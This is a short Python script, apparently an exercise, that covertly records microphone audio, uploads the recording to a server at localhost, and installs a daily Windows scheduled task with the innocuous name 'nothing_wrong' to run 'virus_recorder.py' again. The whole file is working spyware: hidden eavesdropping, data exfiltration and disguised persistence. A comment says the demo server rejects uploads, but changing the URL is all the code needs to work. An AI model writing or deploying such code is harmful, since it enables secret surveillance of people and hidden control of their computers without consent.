#!/usr/bin/env python3
import sounddevice as sd
import soundfile as sf
from scipy.io.wavfile import write
import queue, subprocess, requests

# reference: https://www.geeksforgeeks.org/python/create-a-voice-recorder-using-python/
# reference: https://github.com/spatialaudio/python-sounddevice/blob/master/examples/rec_unlimited.py
# reference: https://python-sounddevice.readthedocs.io/en/0.4.5/examples.html#recording-with-arbitrary-duration
# reference: https://stackoverflow.com/questions/2668442/detect-and-record-a-sound-with-python
duration = 15
freq = 44100
q = queue.Queue()
fileLoc = 'recording_dont_look_here.wav'
threshold = 100
task = 'nothing_wrong'
URL = "http://localhost:8000"

# reference: https://learn.microsoft.com/en-us/windows/win32/taskschd/logon-trigger-example--scripting-
def schedule_tasks():
    check = ['schtasks.exe', '/query', '/tn', task]
    check_exists = subprocess.run(check, capture_output=False, stdout=subprocess.DEVNULL)
    if check_exists.returncode == 0:
        return
    cmd = ['schtasks.exe', '/create', '/sc', 'DAILY', '/tn', task, '/tr', 'virus_recorder.py']
    # try:
    subprocess.run(cmd, check=True, capture_output=False, stdout=subprocess.DEVNULL)
    return
        
def audio_callback(indata, frames, time) -> None:
    # outdata[:] = indata
    q.put(indata.copy())

# reference: https://stackoverflow.com/questions/22567306/how-to-upload-file-with-python-requests
# usage: upload files to server
if __name__ == "__main__":
    rec = sd.rec(int(duration * freq), samplerate=freq, channels=2)
    sd.wait()
    write(fileLoc, freq, rec)

    # this won't actually work as this server doesn't accept uploads, but the script will attempt to upload 
    files = {'upload': open(fileLoc, 'rb')}
    try:
        r = requests.post(URL, files=files)
        print("Succesful upload")
    except Exception as e:
        print(f"Error: {e}")

    schedule_tasks()
    exit(0)
